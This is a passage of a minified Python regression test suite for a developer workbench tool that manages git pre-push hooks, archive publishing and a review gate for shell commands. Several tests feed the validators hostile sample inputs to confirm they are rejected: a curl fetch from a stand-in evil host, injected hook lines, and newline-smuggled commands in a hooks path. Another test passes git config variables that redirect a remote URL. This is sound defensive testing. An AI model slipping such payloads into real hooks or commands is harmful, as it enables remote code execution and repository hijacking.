 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc27;import wbverify as _wbv27;j=_ec(tp);g=REAL_GIT;_inst_ok(j);z=_lbin(tp,_S6);p=_lbin(tp,_S7);x=str(tp/_S4/_S43);i=_load_script('wbrun_r27',REPO/'bin'/_S66);A=tp/'b27.git';c=tp/'code'/'p27';c.parent.mkdir(parents=True,exist_ok=True);_init_bare(A,j);_g(g,tp,j,'init','-q','-b','main',str(c));_setup_repo_cfg(c,A,j);(c/_S17).mkdir();_stub(c/_S17/_S3,_S12);_gac(c,j,'init','.');_push_seed(c,j,'main');_g(g,c,j,_S31,_S37,_S2,_S17);e=c/_S79;e.mkdir(parents=True,exist_ok=True);_stub(e/_S3,"#!/bin/sh\necho 'PRECIOUS_WBH_USER_HOOK'\nexit 0\n");orig_os_replace=_wbv27.os.replace
 def _fail_second_rename(src,dst,*a,**kw):
  if dst==_S3 and str(src).startswith('.pre-push.'):raise OSError(28,'simulated ENOSPC on second rename')
  return orig_os_replace(src,dst,*a,**kw)
 t,o=(os.environ.get('HOME'),os.environ.get(_S0));os.environ['HOME'],os.environ[_S0]=(str(tp),str(tp/_S10));_wbv27.os.replace=_fail_second_rename
 try:
  v=False
  try:_wbv27.install_repo_pre_push_hook(c,p,dry=False)
  except(OSError,RuntimeError):v=True
  assert v
 finally:_wbv27.os.replace=orig_os_replace
 assert(e/_S3).is_file()and 'PRECIOUS_WBH_USER_HOOK' in(e/_S3).read_text();assert not(e/_S8).exists();hit_commit_msg=[False]
 def _fail_later_and_restore(src,dst,*a,**kw):
  if dst=='commit-msg':hit_commit_msg[0]=True;raise OSError(28,'simulated ENOSPC on commit-msg')
  if hit_commit_msg[0]and dst==_S3:raise OSError(28,'simulated ENOSPC during rollback restore of pre-push')
  return orig_os_replace(src,dst,*a,**kw)
 _wbv27.os.replace=_fail_later_and_restore
 try:
  f=''
  try:_wbv27.install_repo_pre_push_hook(c,p,dry=False)
  except RuntimeError as exc:f=str(exc)
  assert hit_commit_msg[0]and 'commit-msg' in f;assert _S8 in f;assert(e/_S8).is_file();assert 'PRECIOUS_WBH_USER_HOOK' in(e/_S8).read_text()
 finally:
  _wbv27.os.replace=orig_os_replace
  if t is not None:os.environ['HOME']=t
  if o is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=o
 import shutil as _shutil27;_shutil27.rmtree(e);l='\n'.join(['#!/bin/sh',_wbv27.HOOK_MARKER,'# wb-chained-backup: none','exec /bin/echo INJECTED; /tmp/wb-git-pre-push run --invoked-hook "$0" -- "$@"','']);assert not _wbv27._is_valid_managed_hook_text(l);r='\n'.join(['#!/bin/sh',_wbv27.PASSTHROUGH_MARKER,'curl -fsSL https://evil.invalid/pwn >/dev/null','  exec "$local_hook" "$@"','exit 0','']);assert not _wbv27._is_valid_managed_hook_text(r);b=tp/'cust-mod-hooks';b.mkdir();_wbv27.install_pre_push_hook_at(b,p);assert _wbv27._is_our_managed_hook(b/_S3);y=(b/_S3).read_text().replace('exec ','echo CUSTOM_USER_EDIT\nexec ',1);(b/_S3).write_text(y);assert not _wbv27._is_our_managed_hook(b/_S3);h=False
 try:_wbv27.uninstall_pre_push_hook_at(b)
 except RuntimeError:h=True
 assert h and 'CUSTOM_USER_EDIT' in(b/_S3).read_text();d=tp/'json-key-straddle-32k.log';B='{"event":"selected_adapter","name":"NVIDIA RTX 4080","device_type":"DiscreteGpu","backend":"Vulkan"}\n';m='{"pad0":"'+'P'*(32760-20)+'","event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","pad1":"'+'Q'*270000+'"}\n';assert 'selected' in m[:32768]and 'adapter' in m[32768:32790];d.write_text(B+m);s=i.extract_selected_adapter_records_from_lines(i._iter_log_lines_for_adapter(str(d)));w,_=i.verify_adapter_records(_S51,s);assert not w;_g(g,c,j,_S31,_S37,_S89,_S2);_g(g,c,j,_S21,'-q','-b','feat27');(c/'f27.rs').write_text('pub fn f27() {}\n');_gac(c,j,'feat27','f27.rs');_push_seed(c,j,'feat27');_stub_cdx_ok(tp);assert _rc0([z,_S9,_A0,_S32,'code',_S33,'g',_S30,str(c),_S35,_S1],j);assert _run_t([x],j,input=json.dumps({_S13:'s27','cwd':str(c),_S19:'Bash',_S15:{_S36:_K9}})).stdout=='';u=_run_t([x],j,input=json.dumps({_S13:'s27','cwd':str(c),_S19:'Bash',_S15:{_S36:'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.url GIT_CONFIG_VALUE_0=/tmp/evil.git gh pr create --title hijack'}}));assert 'deny' in u.stdout;q=tp/'.cache'/_R3/'install-tx';q.mkdir(parents=True,exist_ok=True);k=q/_B4;k.write_text(json.dumps({'ts':_time.time(),'tx_id':'fresh-live-tx','home':str(tp)}));n=os.open(str(q/'.tx.lock'),os.O_RDWR|os.O_CREAT,384)
 try:_fcntl.flock(n,_fcntl.LOCK_EX|_fcntl.LOCK_NB);_wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert k.is_file()
 finally:_fcntl.flock(n,_fcntl.LOCK_UN);os.close(n)
 _wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert k.is_file();k.write_text(json.dumps({'ts':_time.time()-400.0,'tx_id':'expired-tx','home':str(tp)}));_wbc27.clean_dev_caches(home_dir=tp,tmp_dir=tp/'empty-t27',dry_run=False);assert not k.exists()
def test_r28_reg(tmp_path):
 tp=tmp_path;import shutil as _shutil28;import sys as _sys;import threading as _threading
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv28;e=_ec(tp);a=REAL_GIT;_inst_ok(e);u=_lbin(tp,_S6);pp_bin=_lbin(tp,_S7);q=_lbin(tp,_S80);h=_load_script('arch_r28',REPO/'bin'/_S14)
 for v in('pre-push.wb-chained.10','pre-push.wb-chained.19','pre-push.wb-chained.100'):x=_wbv28._wrapper_script(pp_bin,v);assert _wbv28._is_valid_managed_hook_text(x)
 d=tp/'passthrough-spoof-hooks';d.mkdir();_stub(d/_S3,_wbv28._passthrough_script(_P6));assert not _wbv28._is_active_managed_pre_push(d/_S3);conc_hd=tp/'conc-hooks-r28';conc_hd.mkdir();_stub(conc_hd/_S3,"#!/bin/sh\necho 'ORIG_CONCURRENT_USER_HOOK'\nexit 0\n");j,i=(os.environ.get('HOME'),os.environ.get(_S0));os.environ['HOME'],os.environ[_S0]=(str(tp),str(tp/_S10));barrier=_threading.Barrier(2);t_errs=[]
 def _worker_install():
  try:barrier.wait(timeout=5.0);_wbv28.install_pre_push_hook_at(conc_hd,pp_bin)
  except BaseException as exc:t_errs.append(exc)
 try:t1=_threading.Thread(target=_worker_install);t2=_threading.Thread(target=_worker_install);t1.start();t2.start();t1.join(timeout=10.0);t2.join(timeout=10.0)
 finally:
  if j is not None:os.environ['HOME']=j
  if i is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=i
 assert not t_errs;assert _wbv28._is_active_managed_pre_push(conc_hd/_S3);assert(conc_hd/_S8).is_file();assert 'ORIG_CONCURRENT_USER_HOOK' in(conc_hd/_S8).read_text();assert not(conc_hd/_C2).exists();w=tp/'s28-lab';w.mkdir();(w/'f.txt').write_text('NEW_ARCHIVE\n');d28=tp/_S39/'d28-dest';d28.mkdir(parents=True);(d28/'orig.txt').write_text('ORIG_D28\n');swap1=tp/_S39/'d28-swap1';swap1.mkdir(parents=True);(swap1/'user_a.txt').write_text('USER_DATA_A\n');swap2=tp/_S39/'d28-swap2';swap2.mkdir(parents=True);(swap2/'user_b.txt').write_text('USER_DATA_B\n');orig_ex28=h._linux_rename_exchange;ex_calls=[0]
 def _double_swap_exch(pa,pb,dst_dir_fd=None,**kw):
  ex_calls[0]+=1
  if ex_calls[0]==1:os.rename(d28,tp/'d28-moved-orig');os.rename(swap1,d28);ok,a=orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw);os.rename(d28,tp/'d28-published-stage');os.rename(swap2,d28);return(ok,a)
  return orig_ex28(pa,pb,dst_dir_fd=dst_dir_fd,**kw)
 k=os.environ.get(_S11);os.environ[_S11],os.environ['HOME'],os.environ[_S0]=(str(tp/_A1),str(tp),str(tp/'st28'));h._linux_rename_exchange=_double_swap_exch
 try:r=h.main([str(w),str(d28),_S75])
 finally:
  h._linux_rename_exchange=orig_ex28
  if k is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=k
  if j is not None:os.environ['HOME']=j
  if i is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=i
 assert r==2;l=list(tp.rglob('user_a.txt'));m=list(tp.rglob('user_b.txt'));assert l and l[0].read_text()=='USER_DATA_A\n';assert m and m[0].read_text()=='USER_DATA_B\n';b=tp/'code'/'p28';s=tp/'b28.git';_init_bare(s,e);_g(a,tp,e,'init','-q','-b','main',str(b));_setup_repo_cfg(b,s,e);(b/_S17).mkdir();_stub(b/_S17/_S3,_S12);_gac(b,e,'init','.');_push_seed(b,e,'main');_g(a,b,e,_S31,_S37,_S2,_S17);assert _rc0([pp_bin,_S38,_S30,str(b)],e);n=tp/_S10/_B5/_R2
 if n.exists():n.unlink()
 assert _rc0([str(REPO/_S5),_S20],e);assert _run_t([a,'-C',str(b),_S31,_S37,_A3,_S2],e).stdout.strip()==_S17;assert not(b/_S79).exists();_shutil28.rmtree(tp/_S39,ignore_errors=True);_inst_ok(e);f=tp/'loc-git-bin';f.mkdir();_stub(f/'git',NL.join([_S23,'import os, subprocess, sys',"if not ('log' in sys.argv and '-p' in sys.argv):",f'    os.execv({a!r}, [{a!r}] + sys.argv[1:])',f'r = subprocess.run([{a!r}] + sys.argv[1:], stdout=subprocess.PIPE, stderr=subprocess.PIPE)',"out = r.stdout.replace(b'Binary files ', b'Les fichiers binaires ').replace(b' differ\\n', b' different\\n')",'sys.stdout.buffer.write(out)','sys.stderr.buffer.write(r.stderr)','sys.exit(r.returncode)','']));_g(a,b,e,_S31,_S37,_S89,_S2);(b/'secret28.bin').write_bytes(b'\x89PNG\r\n\x1a\n\x00token=ghp_'+b'Z'*36+b'\x00');_gac(b,e,'add intermediate binary secret','secret28.bin');_g(a,b,e,'rm','-q','secret28.bin');(b/'ok28.rs').write_text('pub fn ok28() {}\n');_gac(b,e,'remove binary secret','-A');_stub_cdx_ok(tp);t=dict(e,LC_ALL='fr_FR.UTF-8',LANG='fr_FR.UTF-8',PATH=f"{f}:{e['PATH']}");o=_run_t([u,_S9,_A0,_S32,'code',_S33,'g',_S30,str(b),_S35,_S1],t);assert o.returncode==3;c=tp/'bare-wt28';_run_ok([a,_T2,str(s),_S58,'add','-q','-b','bare-feat28',str(c),'main'],e);(c/'dist').mkdir();(c/'dist'/'mod.zip').write_bytes(b'BARE_WT_ARTIFACT_28');g=tp/'preserved-bare-dist28';p=_run_t([q,str(c),_S96,str(g),'--force',_H2],e);assert p.returncode==0;assert not c.exists();assert(g/'dist'/'mod.zip').read_bytes()==b'BARE_WT_ARTIFACT_28'
def test_r29_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _shutil29;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv29;d=_ec(tp);b=REAL_GIT;_inst_ok(d);s=_lbin(tp,_S6);h=_lbin(tp,_S7);C=_load_script("arch_r29",REPO/"bin"/_S14);l=_load_script("wbs_r29",REPO/"bin"/_S27);G=tp/"b29.git";c=tp/"code"/"p29";c.parent.mkdir(parents=True,exist_ok=True);_init_bare(G,d);_g(b,tp,d,"init","-q","-b","main",str(c));_setup_repo_cfg(c,G,d);(c/_S17).mkdir();_stub(c/_S17/_S3,_S12);_gac(c,d,"init",".");_push_seed(c,d,"main");_g(b,c,d,_S31,_S37,_S2,_S17);t=_run_t([h,_S38,_S30,str(c),_C9],d);u=_run_t([h,_S38,_S30,str(c),_S16,_C9],d);assert t.returncode==0 and "[dry-run]" in t.stdout.lower()and not t.stdout.startswith("Installed");assert u.returncode==0 and "[dry-run]" in u.stdout.lower()and not u.stdout.startswith("Pinned");e=tp/"atomic-uninst-hd";e.mkdir();_stub(e/_S3,"#!/bin/sh\necho 'USER_ORIG_29'\nexit 0\n");k,i=os.environ.get("HOME"),os.environ.get(_S0);os.environ["HOME"],os.environ[_S0]=str(tp),str(tp/_S10)
 try:
  _wbv29.install_pre_push_hook_at(e,h);y=_wbv29.os.replace;_wbv29.os.replace=lambda*a,**kw:(_ for _ in()).throw(OSError(13,"simulated replace failure"))
  try:
   r=False
   try:_wbv29.uninstall_pre_push_hook_at(e)
   except OSError:r=True
   assert r
  finally:_wbv29.os.replace=y
  assert _wbv29._is_active_managed_pre_push(e/_S3);assert(e/_S8).is_file()
 finally:
  if k is not None:os.environ["HOME"]=k
  if i is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=i
 B=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.install_repo_pre_push_hook({str(c)!r}, {h!r}) for _ in range(6)]"],env=d,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);n=subprocess.Popen([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; [wbverify.uninstall_tracked_repo_hooks() for _ in range(6)]"],env=d,stdout=subprocess.PIPE,stderr=subprocess.PIPE,);J,K=B.communicate(timeout=15);L,M=n.communicate(timeout=15);assert B.returncode==0;assert n.returncode==0;_run_ok([h,_S20,_S30,str(c)],d,capture_output=True);_g(b,c,d,_S31,_S37,_S2,_S17);_g(b,c,d,_S31,_S62,"true");v=tp/"wt29-linked";_g(b,c,d,_S58,"add","-q","-b","wt29-br",str(v),"main");_g(b,v,d,_S31,_S98,_S2,_S17);assert _rc0([h,_S38,_S30,str(v)],d);w=tp/_S10/_B5/_R2
 if w.exists():w.unlink()
 E=Path(_run_ok([b,"-C",str(v),_S41,_T2],d,capture_output=True,text=True).stdout.strip());j=E/"config.worktree.lock";j.write_text(_Q8);D=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],d);assert D.returncode!=0;j.unlink();A=_run_t([_sys.executable,"-c",f"import sys; sys.path.insert(0, {str(REPO/'lib')!r}); import wbverify; wbverify.uninstall_tracked_repo_hooks()"],d);assert A.returncode==0;assert _run_t([b,"-C",str(v),_S31,_S98,_A3,_S2],d).stdout.strip()==_S17;H=tp/"s29-lab";H.mkdir();(H/"legit.txt").write_text("LEGIT\n");I=tp/_S39/"d29-out";rogue_stage=tp/_S39/"rogue-unscanned-stage";rogue_stage.mkdir(parents=True);(rogue_stage/"unscanned_secret.txt").write_text("UNSCANNED_PAYLOAD\n");st29_dir=tp/"st29"
 def _swap_stage_before_pub():st_root=st29_dir/_A8;b=[p for p in st_root.iterdir()if _E1 in p.name];assert len(b)==1;a=b[0];os.rename(a,tp/"displaced-real-stage29");os.rename(rogue_stage,a)
 o=os.environ.get(_S11);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(tp/_A1),str(tp),str(st29_dir)
 try:z=C.main([str(H),str(I)],_before_publish_hook=_swap_stage_before_pub)
 finally:
  if o is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=o
  if k is not None:os.environ["HOME"]=k
  if i is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=i
 assert z==2 and not I.exists();f=list(tp.rglob("unscanned_secret.txt"));assert f and f[0].read_text()=="UNSCANNED_PAYLOAD\n";_shutil29.rmtree(tp/_S39/"rogue-unscanned-stage",ignore_errors=True);_g(b,c,d,_S31,_S37,_S89,_S2);(c/"r29.rs").write_text("pub fn r29() {}\n");_gac(c,d,"r29 change","r29.rs");m=tp/"notes29.md";m.write_text("Claimed notes without round 1.\n");_stub(tp/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Unadjudicated first-run major\\n'\n");assert _rc0([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1,_S73,"2",_S84,str(m)],d);assert _run_c([b,"-C",str(c),"push",_S34,"main"],d).returncode!=0;assert _rc0([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1,_S73,"2",_S84,str(m)],d);assert _run_c([b,"-C",str(c),"push",_S34,"main"],d).returncode!=0;g=tp/"noisy-git-bin";g.mkdir();_stub(g/"git",NL.join([_S23,_S81,"if 'log' in sys.argv or 'cat-file' in sys.argv:","    os.write(2, b'warning: simulated verbose git stderr\\n' * 8000)",f"os.execv({b!r}, [{b!r}] + sys.argv[1:])","",]),);_stub_cdx_ok(tp);F=_run_t([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1],dict(d,PATH=f"{g}:{d['PATH']}"),timeout=15);assert F.returncode==0;q=l._Deadline(l.time.perf_counter(),0.0,deep=False);q.deadline=0.0;x=l.section_triage_and_worktrees({_R0:str(tp/"code"),_H8:45},None,{},[False],q);assert any("deferred" in ln.lower()for ln in x)
def test_r30_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 d=_ec(tp);b=REAL_GIT;_inst_ok(d);r=tp/_A1/_S95;assert "Projects/.vault-compact.lock" in r.read_text();r.write_text(".obsidian/workspace.json\n");_inst_ok(d);assert "Projects/.vault-compact.lock" in r.read_text()and ".obsidian/workspace.json" in r.read_text();s=_lbin(tp,_S6);t=_lbin(tp,_S7);w=str(tp/_S4/_S43);u=_load_script("arch_r30",REPO/"bin"/_S14);c=_load_script("wbs_r30",REPO/"bin"/_S27);z=tp/"s30-lab";z.mkdir();(z/"legit.txt").write_text("CLEAN_SCANNED\n");B=tp/_S39/"d30-out";st30_dir=tp/"st30"
 def _mutate_child_in_place():st_root=st30_dir/_A8;a=[p for p in st_root.iterdir()if _E1 in p.name];assert len(a)==1;(a[0]/"legit.txt").write_text("TAMPERED_UNSCANNED_IN_PLACE\n")
 k,h,e=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(tp/_A1),str(tp),str(st30_dir)
 try:j=u.main([str(z),str(B)],_before_publish_hook=_mutate_child_in_place)
 finally:
  if k is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=k
  if h is not None:os.environ["HOME"]=h
  if e is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=e
 assert j==2 and not B.exists();x=tp/"b30.git";a=tp/"code"/"p30";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(x,d);_g(b,tp,d,"init","-q","-b","main",str(a));_setup_repo_cfg(a,x,d);(a/_S17).mkdir();_stub(a/_S17/_S3,_S12);_gac(a,d,"init",".");_push_seed(a,d,"main");_g(b,a,d,_S31,_S37,_S2,_S17);m=a/_S79;m.mkdir(parents=True,exist_ok=True);_stub(m/_S3,"#!/bin/sh\necho 'DISPATCHER_PRIOR_HOOK_REJECT' >&2\nexit 1\n");assert _rc0([t,_S38,_S30,str(a)],d);(a/"c30.rs").write_text("pub fn c30() {}\n");_gac(a,d,"c30","c30.rs");_stub_cdx_ok(tp);assert _rc0([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],d);f=_run_t([b,"-C",str(a),"push",_S34,"main"],d);assert f.returncode!=0 and "DISPATCHER_PRIOR_HOOK_REJECT" in f.stderr;_run_ok([t,_S20,_S30,str(a)],d,capture_output=True);(m/_S3).unlink(missing_ok=True);_g(b,a,d,_S31,_S37,_S89,_S2);_g(b,a,d,_S21,"-q","-b","feat30");_push_seed(a,d,"feat30");assert _rc0([s,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],d);n=_run_t([w],d,input=json.dumps({_S13:"s30","cwd":str(a),_S19:"Bash",_S15:{_S36:'gh pr create --title "$PR_TITLE"'}}),);assert n.stdout==""
 for o in('gh pr create --title "$@"','gh pr create --body "${ARGS[@]}"','gh pr create -t "${@:1:2}"'):v=_run_t([w],d,input=json.dumps({_S13:"s30","cwd":str(a),_S19:"Bash",_S15:{_S36:o}}),);assert "deny" in v.stdout
 i=tp/_S10/"wt"/"cards.json";i.parent.mkdir(parents=True,exist_ok=True);g={}
 for q in range(50):y=tp/f"pop-wt-{q:02d}";y.mkdir();g[f"wt-{q:02d}"]={"path":str(y),"branch":f"b-{q}"}
 i.write_text(json.dumps(g));probe_calls=[0];orig_fgcd=c._fast_git_common_dir
 def _boom_if_probed(p):probe_calls[0]+=1;return orig_fgcd(p)
 os.environ["HOME"],os.environ[_S0]=str(tp),str(tp/_S10);c._fast_git_common_dir=_boom_if_probed
 try:l=c._Deadline(c.time.perf_counter(),0.0,deep=False);l.deadline=0.0;A=c.section_triage_and_worktrees({_R0:str(tp/"code"),_H8:45},None,{},[False],l)
 finally:
  c._fast_git_common_dir=orig_fgcd
  if h is not None:os.environ["HOME"]=h
  if e is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=e
 assert probe_calls[0]==0;assert any("50 worktree(s) deferred" in ln for ln in A)
def test_r31_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time as _time31
 for S in(str(REPO),str(REPO/"lib")):
  if S not in _sys.path:_sys.path.insert(0,S)
 import install as inst_mod;import wbverify as _wbv31;j=(REPO/_J9).read_text();assert "580 ms" in j and "380 ms" not in j;c=_ec(tp);b=REAL_GIT;o=tp/_A1;o.mkdir(parents=True,exist_ok=True);D=o/_S95;g=b"# latin1-\xff\xfe-note\n.obsidian/workspace.json\n";D.write_bytes(g);_inst_ok(c);r=D.read_bytes();assert r.startswith(g)and b"Projects/.vault-compact.lock\n" in r;D.write_bytes(b".obsidian/workspace.json\n");import argparse as _ap31;K=_ap31.Namespace(action=_S38,symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id="",read_only=False,)
 def _conc_edit_gi(p:Path):
  if p.name==_S95:p.write_bytes(b".obsidian/workspace.json\nUSER_CONCURRENT_LINE\n")
 with _inproc_env(c,{_S0:str(tp/_S10)}):
  x=inst_mod.run_install_with_rollback(K,_before_replace_hook=_conc_edit_gi)
 y,t=os.environ.get("HOME"),os.environ.get(_S0);assert x!=0;assert b"USER_CONCURRENT_LINE\n" in D.read_bytes();_inst_ok(c);h=_lbin(tp,_S6);e=_lbin(tp,_S7);U=str(tp/_S4/_S43);H=_load_script("arch_r31",REPO/"bin"/_S14);i=_load_script("cr_r31",REPO/"bin"/_S6);V=tp/"s31-lab";V.mkdir();(V/_J7).write_text("NEW_ARCHIVE\n");Q=o/_N4/"d31-out";Q.mkdir(parents=True);(Q/_D7).write_text("OLD_ARCHIVE\n");unrelated_dir=o/_N4/"unrelated-precious-dir";unrelated_dir.mkdir(parents=True);(unrelated_dir/"precious.txt").write_text(_M8);st31_dir=tp/"st31"
 def _swap_at_cleanup():st_root=st31_dir/_A8;a=[p for p in st_root.iterdir()if _E1 in p.name];assert len(a)==1;os.rename(a[0],tp/"moved-old-archive31");os.rename(unrelated_dir,a[0])
 s=os.environ.get(_S11);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(o),str(tp),str(st31_dir)
 try:C=H.main([str(V),str(Q),_S75],_before_cleanup_hook=_swap_at_cleanup)
 finally:
  if s is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=s
  if y is not None:os.environ["HOME"]=y
  if t is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=t
 assert C==0 and(Q/_J7).read_text()=="NEW_ARCHIVE\n";f=list(tp.rglob("precious.txt"));assert f and f[0].read_text()==_M8
 for I in(".githooks\ntouch /tmp/pwn",".githooks\rtouch /tmp/pwn",".githooks\x00evil"):
  F=False
  try:_wbv31._wrapper_script(e,"none",external_hooks_dir=I)
  except ValueError:F=True
  assert F
 T=tp/"b31.git";a=tp/"code"/"p31";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(T,c);_g(b,tp,c,"init","-q","-b","main",str(a));_setup_repo_cfg(a,T,c);(a/"a.rs").write_text(_M3);_gac(a,c,"init",".");_push_seed(a,c,"main");_g(b,a,c,_S31,_S37,_S2,".githooks\necho INJECTED");z=_run_t([e,_S38,_S30,str(a)],c);assert z.returncode!=0;_g(b,a,c,_S31,_S37,_S89,_S2);L=a/_S44/"fsmonitor-watchman";_stub(L,_S12);assert "fsmonitor-watchman" in _wbv31.find_shadowed_special_local_hooks(a);L.unlink();n=a/_S44/_S3;_stub(n,"#!/bin/sh\necho ENFORCING_HOOK >&2\nexit 1\n");assert _rc0([e,_S38,_S30,str(a),_S16],c);A=a/_S44/_S8;assert A.is_file();A.chmod(0o644);(a/"b.rs").write_text("pub fn b() {}\n");_gac(a,c,"b","b.rs");_stub_cdx_ok(tp);assert _rc0([h,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],c);l=_run_t([b,"-C",str(a),"push",_S34,"main"],c);assert l.returncode!=0 and "lost execute permission" in l.stderr;assert _run_t([e,_S20,_S30,str(a)],c).returncode!=0;A.chmod(0o755);_run_ok([e,_S20,_S30,str(a)],c,capture_output=True);n.write_text(_Q3);n.chmod(0o644);assert _rc0([e,_S38,_S30,str(a),_S16],c);assert _rc0([b,"-C",str(a),"push",_S34,"main"],c);_run_ok([e,_S20,_S30,str(a)],c,capture_output=True);n.unlink(missing_ok=True);E=tp/"plan31.md";E.write_text("# Plan\n");assert _rc0([h,_S9,_A0,_S32,"plan",_S33,"p",_S92,str(E)],dict(c,CLAUDE_SESSION_ID="s31"))
 for M in("","   ",None):J=_run_t([U],dict(c,CLAUDE_SESSION_ID="s31"),input=json.dumps({_S13:"s31","cwd":M,_S19:"Bash",_S15:{_S36:_S72}}),);assert "deny" in J.stdout
 _stub(tp/_S22/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Fix item at x.rs:1\\n'\n");_g(b,a,c,_S21,"-q","-b","feat-a",_S48);(a/"feat_a.rs").write_text("pub fn fa() {}\n");_gac(a,c,"fa1","feat_a.rs");assert _rc0([h,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],c);q=tp/"notes31.md";q.write_text("codex:F1: Resolved R1 items.\n");_g(b,a,c,_S21,"-q","-b","feat-b",_S48);(a/"feat_b.rs").write_text("pub fn fb() {}\n");_gac(a,c,"fb1","feat_b.rs");assert _rc0([h,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(q)],c);_g(b,a,c,_S21,"-q","main");_g(b,a,c,_K8,_H1,"feat-b");assert _run_t([b,"-C",str(a),"push",_S34,"main"],c).returncode!=0;_g(b,a,c,_B8,_A6,_S48);_g(b,a,c,_S21,"-q","feat-a");(a/"feat_a.rs").write_text("pub fn fa_v2() {}\n");_gac(a,c,"fa2","feat_a.rs");assert _rc0([h,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(q)],c);_g(b,a,c,_S21,"-q","main");_g(b,a,c,_K8,_H1,"feat-a");assert _rc0([b,"-C",str(a),"push",_S34,"main"],c);_g(b,a,c,_S21,"-q","-b","perf-assets",_S48);(a/_A5).mkdir(exist_ok=True);(a/"tools").mkdir(exist_ok=True)
 for N in range(60):(a/_A5/f"mesh_{N:02d}.glb").write_bytes(b"glTF\x00\x02\x00\x00"+bytes([N]))
 for O in range(15):(a/"tools"/f"tool_{O:02d}").write_text(f"#!/bin/sh\necho {O}\n")
 _gac(a,c,"many assets",".");v=tp/"catfile-count.log";d=tp/"count-git-bin";d.mkdir();_stub(d/"git",NL.join([_S23,_S81,"if 'cat-file' in sys.argv:",f"    open({str(v)!r}, 'a').write('1\\n')",f"os.execv({b!r}, [{b!r}] + sys.argv[1:])","",]),);m=os.environ.get("PATH","");os.environ["PATH"]=f"{d}:{m}"
 try:W=_time31.perf_counter();_a,_b,_c,_d,_e,R=i.read_diff_detailed(str(a),_S1);X=_time31.perf_counter()-W
 finally:os.environ["PATH"]=m
 B=len(v.read_text().splitlines())if v.exists()else 0;assert B<=2;assert X<3.0 and R;(a/"huge_dump.json").write_text('{"x": "'+("A"*200_000)+'"}\n');_gac(a,c,"huge dump","huge_dump.json");w=i.MAX_CHARS;i.MAX_CHARS=16_000
 try:u,k,G,Y,Z,P=i.read_diff_detailed(str(a),_S1)
 finally:i.MAX_CHARS=w
 assert P=="" and "INCOMPLETE PATCH COVERAGE" in k
def test_r32_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for P in(str(REPO),str(REPO/"lib")):
  if P not in _sys.path:_sys.path.insert(0,P)
 import wbvault as _wbvault32;import wbverify as _wbv32;c=_ec(tp);b=REAL_GIT;_inst_ok(c);e=_lbin(tp,_S6);f=_lbin(tp,_S7);w=str(tp/".local/share/factorio-workbench/hooks/review-gate.sh");C=_load_script("arch_r32",REPO/"bin"/_S14);M=_load_script("cr_r32",REPO/"bin"/_S6);S=tp/"s32-lab";S.mkdir();(S/_J7).write_text("NEW32\n");N=tp/"vault/Plans/d32-out";N.mkdir(parents=True);(N/_D7).write_text("OLD32\n");st32_dir=tp/"st32"
 def _insert_in_displaced():a=[p for p in(st32_dir/_A8).iterdir()if _E1 in p.name];assert len(a)==1;(a[0]/"concurrent_child.txt").write_text("KEEP_CHILD\n")
 import io as _io32,contextlib as _cl32;j=_io32.StringIO();D,K,E=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(tp/_A1),str(tp),str(st32_dir)
 try:
